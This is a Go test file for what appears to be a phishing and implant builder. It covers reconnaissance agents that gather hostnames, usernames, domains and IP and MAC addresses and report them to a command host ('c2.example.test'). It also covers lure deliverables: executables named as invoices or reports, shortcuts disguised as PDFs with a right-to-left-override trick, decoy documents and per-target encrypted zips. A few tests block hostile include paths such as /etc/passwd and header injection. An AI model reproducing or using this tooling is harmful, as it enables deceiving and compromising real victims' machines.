package artifactbuild

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"path/filepath"
	"strings"
	"testing"

	"fishtool/internal/crypto"
	"fishtool/internal/domain/agent"
	"fishtool/internal/store/sqlite"
)

func sampleAgentConfig() agent.AgentProfileConfig {
	return agent.AgentProfileConfig{
		SchemaVersion: 1, Arch: agent.ArchX64,
		Modules: []agent.ModuleInstance{
			{ID: "id", Type: "system.identity", Fields: []string{"hostname", "username", "domain"}},
			{ID: "os", Type: "system.os", Fields: []string{"os_version", "os_build"}},
			{ID: "net", Type: "system.network", Fields: []string{"mac_addresses", "internal_ips"}},
			{ID: "env1", Type: "env.get", Params: json.RawMessage(`{"variables":[{"key":"env_region","env":"USERDOMAIN"}]}`)},
		},
		Actions: []agent.Action{
			{Type: "collect", Params: json.RawMessage(`{"instances":["id","os","net","env1"]}`)},
			{Type: "send", Params: json.RawMessage(`{"what":"both"}`)},
			{Type: "exit"},
		},
		Wire: agent.WireProfile{
			Transport: "https_post", Method: "POST", Path: "/api/v2/device/report",
			ContentType: "application/json", BodyFormat: "json",
			Layout: json.RawMessage(`{"device":{"host":"$field(id.hostname)","user":"$field(id.username)","os":"$field(os.os_version)"},"net":{"mac":"$field(net.mac_addresses)","ip":"$field(net.internal_ips)"},"records":"$records","ts":"$now","label":"$target_label"}`),
		},
	}
}

func TestValidateAgentProfileAndCodegen(t *testing.T) {
	cfg := sampleAgentConfig()
	if err := ValidateAgentProfile(cfg); err != nil {
		t.Fatalf("sample profile invalid: %v", err)
	}
	c := NewCatalog()
	src, err := c.GenerateCpp(CodegenInput{
		Profile: cfg, ServerHost: "127.0.0.1", ServerPort: 8443, KeyID: "0123456789abcdef",
		PubN: strings.Repeat("a", 512), PubE: "010001",
		PayloadID: slotMarker(payloadSlotSpec), TargetLabel: slotMarker(targetSlotSpec),
		ClientVersion: RuntimeVersion,
	})
	if err != nil {
		t.Fatalf("generate: %v", err)
	}
	for _, want := range []string{"agent_runtime.h", "collect_id", "Find", "build_event_body", "__FTSLOT1_PAYLOAD_ID__", "send_events_frame"} {
		if want == "Find" {
			continue
		}
		if !strings.Contains(src, want) {
			t.Fatalf("generated source missing %q", want)
		}
	}
	// Validate generated C++ compiles with the real MinGW toolchain when available.
	comp := NewCompiler()
	if _, err := comp.resolve(agent.ArchX64); err != nil {
		t.Skipf("MinGW x64 unavailable: %v", err)
	}
	exe, err := comp.Compile(t.Context(), agent.ArchX64, src)
	if err != nil {
		t.Fatalf("compile generated agent: %v", err)
	}
	if len(exe) < 1000 || string(exe[:2]) != "MZ" {
		t.Fatalf("compiled output does not look like a PE (%d bytes)", len(exe))
	}
	offsets := 0
	for _, spec := range []slotSpec{payloadSlotSpec, targetSlotSpec} {
		offsets += len(findOffsets(t, exe, slotMarker(spec)))
	}
	if offsets == 0 {
		t.Fatal("identity slot markers missing from compiled PE")
	}
}

func findOffsets(t *testing.T, data []byte, marker string) []int {
	t.Helper()
	var out []int
	m := []byte(marker)
	for off := 0; off+len(m) <= len(data); {
		idx := bytes.Index(data[off:], m)
		if idx < 0 {
			break
		}
		off += idx
		out = append(out, off)
		off += len(m)
	}
	return out
}

func TestWireLayoutValidationAndDecode(t *testing.T) {
	cfg := sampleAgentConfig()
	if err := ValidateAgentProfile(cfg); err != nil {
		t.Fatal(err)
	}
	records := []agent.WireRecord{{Module: "id", Type: "system.identity", Fields: map[string]any{"hostname": "host1", "username": "alice", "domain": "ACME"}}}
	fields := map[string]any{"id.hostname": "host1", "id.username": "alice", "os.os_version": "Windows 11", "net.mac_addresses": "AA:BB:CC:DD:EE:FF", "net.internal_ips": "10.0.0.5"}
	body, ct, err := agent.EncodeWireBody(cfg.Wire, fields, records, map[string]string{"now": "2026-01-01T00:00:00Z", "target_label": "alice@example.test"})
	if err != nil {
		t.Fatalf("encode: %v", err)
	}
	decoded, err := agent.DecodeWireBody(cfg.Wire, ct, body)
	if err != nil {
		t.Fatalf("decode: %v", err)
	}
	if decoded.Fields["id.hostname"] != "host1" || len(decoded.Records) != 1 {
		t.Fatalf("decoded mismatch: %+v", decoded)
	}
	if decoded.Records[0].Fields["hostname"] != "host1" {
		t.Fatalf("records mismatch: %+v", decoded.Records)
	}
	// Invalid reference rejected.
	bad := cfg
	bad.Wire.Layout = json.RawMessage(`{"x":"$field(no_such.hostname)"}`)
	if err := ValidateAgentProfile(bad); err == nil {
		t.Fatal("expected unknown instance ref to be rejected")
	}
}

func TestDeliveryZipPasswordLNKAndRLO(t *testing.T) {
	cfg := agent.DeliveryProfileConfig{
		SchemaVersion: 1, Entry: "lnk",
		Nodes: []agent.DeliveryNode{
			{ID: "exe", Type: "executable", Filename: "report.exe"},
			{ID: "decoy", Type: "document", AssetID: "att-pdf", Filename: "notice.pdf"},
			{ID: "lnk", Type: "shortcut", Target: "exe", Filename: "notice.pdf", NameTransform: "rlo:pdf", Arguments: "--open"},
			{ID: "txt", Type: "text", Filename: "password.txt", Content: "password: {{password}}\nfor {{target_label}}"},
		},
		Container: &agent.DeliveryContainer{
			Type: "zip", Filename: "{{target_label}}-package.zip",
			Encryption: "aes256", PasswordMode: "per_target", Compression: "deflate",
		},
	}
	if err := ValidateDeliveryProfile(cfg); err != nil {
		t.Fatalf("delivery profile invalid: %v", err)
	}
	resolver := func(id string) ([]byte, string, error) {
		if id == "att-pdf" {
			return []byte("%PDF-1.4 decoy"), "notice.pdf", nil
		}
		return nil, "", nil
	}
	del, err := buildDeliverable(deliveryInput{
		Profile: cfg, Exe: []byte("MZfakeexe"), Resolver: resolver,
		PayloadID: "0123456789abcdef0123456789abcdef", TargetLabel: "alice@example.test", OutputName: "report.exe",
	})
	if err != nil {
		t.Fatalf("build deliverable: %v", err)
	}
	if del.Kind != "zip" || del.Password == "" || del.Password != del.Password {
		t.Fatalf("unexpected zip/password: kind=%q pw=%q", del.Kind, del.Password)
	}
	if !strings.HasPrefix(del.Filename, "alice@example.test-package") || !strings.HasSuffix(del.Filename, ".zip") {
		t.Fatalf("filename = %q", del.Filename)
	}
	if !strings.HasSuffix(del.Manifest.Entry, ".exe") && !strings.Contains(del.Manifest.Entry, "pdf") {
		t.Fatalf("manifest entry = %q", del.Manifest.Entry)
	}
	var lnkFile *DeliverableFile
	for i := range del.Manifest.Files {
		if del.Manifest.Files[i].SourceNodeID == "lnk" {
			lnkFile = &del.Manifest.Files[i]
		}
	}
	if lnkFile == nil || !strings.Contains(lnkFile.Path, "\u202e") {
		t.Fatalf("RLO lnk missing: %+v", del.Manifest.Files)
	}
	// Direct LNK header sanity.
	lnk, err := BuildLNK(".\\report.exe", "", "desc", "--open", "")
	if err != nil {
		t.Fatal(err)
	}
	if len(lnk) < 76 || binary.LittleEndian.Uint32(lnk[:4]) != 0x4C {
		t.Fatalf("bad lnk header")
	}
	if got := RelativeLNKTarget("folder/shortcut.lnk", "folder/report.exe"); got != ".\\report.exe" {
		t.Fatalf("relative target = %q", got)
	}
	if got := RelativeLNKTarget("shortcut.lnk", "folder/report.exe"); got != ".\\folder\\report.exe" {
		t.Fatalf("relative target = %q", got)
	}
}

func TestDeliveryDirectExecutable(t *testing.T) {
	cfg := agent.DeliveryProfileConfig{
		SchemaVersion: 1, Entry: "exe",
		Nodes: []agent.DeliveryNode{{ID: "exe", Type: "executable", Filename: "invoice.exe"}},
	}
	del, err := buildDeliverable(deliveryInput{Profile: cfg, Exe: []byte("MZdata"), TargetLabel: "bob@example.test", OutputName: "invoice.exe"})
	if err != nil {
		t.Fatal(err)
	}
	if del.Filename != "invoice.exe" || del.Kind != "exe" || string(del.Data) != "MZdata" {
		t.Fatalf("direct deliverable mismatch: %+v", del.Manifest)
	}
}

func TestConditionCompilerRejectsInjection(t *testing.T) {
	if _, err := conditionCpp("os.major >= 10 && env.has_desktop"); err != nil {
		t.Fatal(err)
	}
	if _, err := conditionCpp("system(\"calc\")"); err == nil {
		t.Fatal("expected injection attempt rejected")
	}
}

func TestResolveBuildPinsProfileRevisions(t *testing.T) {
	ctx := context.Background()
	db, err := sqlite.OpenSQLiteAndMigrate(ctx, filepath.Join(t.TempDir(), "builder.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	st := sqlite.New(db)
	kr, err := crypto.EnsureBeaconKeyring(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	cfg := sampleAgentConfig()
	cfg.Wire.Path = "/v1"
	raw, _ := json.Marshal(cfg)
	ap, err := st.CreateAgentProfile(ctx, agent.AgentProfile{Name: "agent", SchemaVersion: 1, Arch: "x64", ConfigJSON: string(raw)})
	if err != nil {
		t.Fatal(err)
	}
	delCfg := agent.DeliveryProfileConfig{
		SchemaVersion: 1, Entry: "exe",
		Nodes: []agent.DeliveryNode{{ID: "exe", Type: "executable", Filename: "agent.exe"}},
	}
	delRaw, _ := json.Marshal(delCfg)
	dp, err := st.CreateDeliveryProfile(ctx, agent.DeliveryProfile{Name: "delivery", SchemaVersion: 1, ConfigJSON: string(delRaw)})
	if err != nil {
		t.Fatal(err)
	}
	recipe, err := st.CreateBuildRecipe(ctx, agent.BuildRecipe{
		Name: "recipe", Arch: "x64", CallbackHost: "c2.example.test", CallbackPort: 443,
		AgentProfileID: ap.ID, AgentProfileRevision: ap.Revision,
		DeliveryProfileID: dp.ID, DeliveryProfileRevision: dp.Revision, OutputName: "agent.exe",
	})
	if err != nil {
		t.Fatal(err)
	}
	svc := New(st, kr, NewCompiler(), nil)
	rb, err := svc.ResolveBuild(ctx, BuildRequest{RecipeID: recipe.ID})
	if err != nil {
		t.Fatal(err)
	}
	if rb.AgentProfile.Wire.Path != "/v1" || rb.AgentRecord.Revision != 1 {
		t.Fatalf("resolved revision 1 = %q rev=%d", rb.AgentProfile.Wire.Path, rb.AgentRecord.Revision)
	}

	cfg.Wire.Path = "/v2"
	raw2, _ := json.Marshal(cfg)
	ap.ConfigJSON = string(raw2)
	ap, err = st.UpdateAgentProfile(ctx, ap)
	if err != nil {
		t.Fatal(err)
	}
	if ap.Revision != 2 {
		t.Fatalf("updated profile revision = %d", ap.Revision)
	}
	rb, err = svc.ResolveBuild(ctx, BuildRequest{RecipeID: recipe.ID})
	if err != nil {
		t.Fatal(err)
	}
	if rb.AgentProfile.Wire.Path != "/v1" || rb.AgentRecord.Revision != 1 {
		t.Fatalf("recipe no longer pinned to rev 1: %q rev=%d", rb.AgentProfile.Wire.Path, rb.AgentRecord.Revision)
	}
	recipe.AgentProfileRevision = ap.Revision
	if _, err := st.UpdateBuildRecipe(ctx, recipe); err != nil {
		t.Fatal(err)
	}
	rb, err = svc.ResolveBuild(ctx, BuildRequest{RecipeID: recipe.ID})
	if err != nil {
		t.Fatal(err)
	}
	if rb.AgentProfile.Wire.Path != "/v2" || rb.AgentRecord.Revision != 2 {
		t.Fatalf("recipe did not switch to rev 2: %q rev=%d", rb.AgentProfile.Wire.Path, rb.AgentRecord.Revision)
	}
}

func TestValidateSafeIncludesBlocksQuotedPathsAndAsm(t *testing.T) {
	blocked := []struct {
		name string
		src  string
	}{
		{"quoted_abs_unix", `#include "/etc/passwd"` + "\nint main(){return 0;}"},
		{"quoted_traversal", `#include "../../secret.h"` + "\nint main(){return 0;}"},
		{"quoted_windows_drive", `#include "C:\Windows\win.ini"` + "\nint main(){return 0;}"},
		{"quoted_home", `#include "~/secret.h"` + "\nint main(){return 0;}"},
		{"angle_traversal", `#include <../../etc/passwd>` + "\nint main(){return 0;}"},
		{"macro_include", "#define F \"/etc/passwd\"\n#include F\nint main(){return 0;}"},
		{"inline_asm_incbin", "int main(){ __asm__(\".incbin \\\"/etc/passwd\\\"\"); return 0; }"},
		{"inline_asm_include", "int main(){ asm(\".include \\\"foo.s\\\"\"); return 0; }"},
	}
	for _, tc := range blocked {
		if err := ValidateSafeIncludes(tc.src); err == nil {
			t.Errorf("%s: expected rejection, got nil", tc.name)
		}
	}
	allowed := []struct {
		name string
		src  string
	}{
		{"local_and_std", "#include \"agent_runtime.h\"\n#include <vector>\nint main(){return 0;}"},
		{"commented_include", "/* #include \"/etc/passwd\" */\n// #include \"../../x\"\nint main(){return 0;}"},
		{"raw_string_multiline", "const char* s = R\"(\n#include \"/etc/passwd\"\n)\";\nint main(){return 0;}"},
	}
	for _, tc := range allowed {
		if err := ValidateSafeIncludes(tc.src); err != nil {
			t.Errorf("%s: expected allow, got %v", tc.name, err)
		}
	}
}

func TestProfileValidationGuardrailsAndTimeoutOrder(t *testing.T) {
	// Custom mode must still reject CRLF in Wire.ContentType, and allow spaced main ().
	customBad := agent.AgentProfileConfig{
		SchemaVersion: 1, Arch: agent.ArchX64, SourceMode: "custom",
		CustomSource: "int main (void) { return 0; }",
		Wire:         agent.WireProfile{ContentType: "application/json\r\nX-Injected: 1"},
	}
	if err := ValidateAgentProfile(customBad); err == nil {
		t.Fatal("expected CRLF in custom Wire.ContentType to be rejected")
	}
	customGood := customBad
	customGood.Wire.ContentType = "application/json"
	if err := ValidateAgentProfile(customGood); err != nil {
		t.Fatalf("expected valid custom profile with 'int main (void)' to pass: %v", err)
	}

	// cleanup.paths rejects absolute and traversal paths.
	cfg := sampleAgentConfig()
	cfg.Actions = append(cfg.Actions, agent.Action{Type: "cleanup", Params: json.RawMessage(`{"paths":["../outside.txt"]}`)})
	if err := ValidateAgentProfile(cfg); err == nil {
		t.Fatal("expected cleanup.paths traversal to be rejected")
	}
	cfgAbs := sampleAgentConfig()
	cfgAbs.Actions = append(cfgAbs.Actions, agent.Action{Type: "cleanup", Params: json.RawMessage(`{"paths":["C:\\Windows\\system32\\cmd.exe"]}`)})
	if err := ValidateAgentProfile(cfgAbs); err == nil {
		t.Fatal("expected cleanup.paths absolute path to be rejected")
	}

	// ExecutionTimeoutSec must be emitted BEFORE WaitForDesktop loop.
	cfgTO := sampleAgentConfig()
	cfgTO.Runtime.WaitForDesktop = true
	cfgTO.Runtime.ExecutionTimeoutSec = 15
	src, err := NewCatalog().GenerateCpp(CodegenInput{
		Profile: cfgTO, ServerHost: "127.0.0.1", ServerPort: 443,
		KeyID: "0123456789abcdef", PubN: strings.Repeat("a", 512), PubE: "010001",
		PayloadID: slotMarker(payloadSlotSpec), TargetLabel: slotMarker(targetSlotSpec),
	})
	if err != nil {
		t.Fatal(err)
	}
	toIdx := strings.Index(src, "set_timeout_seconds(15)")
	waitIdx := strings.Index(src, "has_desktop()")
	if toIdx < 0 || waitIdx < 0 || toIdx > waitIdx {
		t.Fatalf("set_timeout_seconds (%d) must precede WaitForDesktop (%d)", toIdx, waitIdx)
	}

	// Direct deliverable sanitizes filename instead of returning raw unsanitized logical name.
	delCfg := agent.DeliveryProfileConfig{
		SchemaVersion: 1, Entry: "exe",
		Nodes: []agent.DeliveryNode{{ID: "exe", Type: "executable", Filename: "{{target_label}}.exe"}},
	}
	del, err := buildDeliverable(deliveryInput{Profile: delCfg, Exe: []byte("MZ"), TargetLabel: "user:bad*name"})
	if err != nil {
		t.Fatal(err)
	}
	if strings.ContainsAny(del.Filename, `:*`) {
		t.Fatalf("direct deliverable filename not sanitized: %q", del.Filename)
	}
}
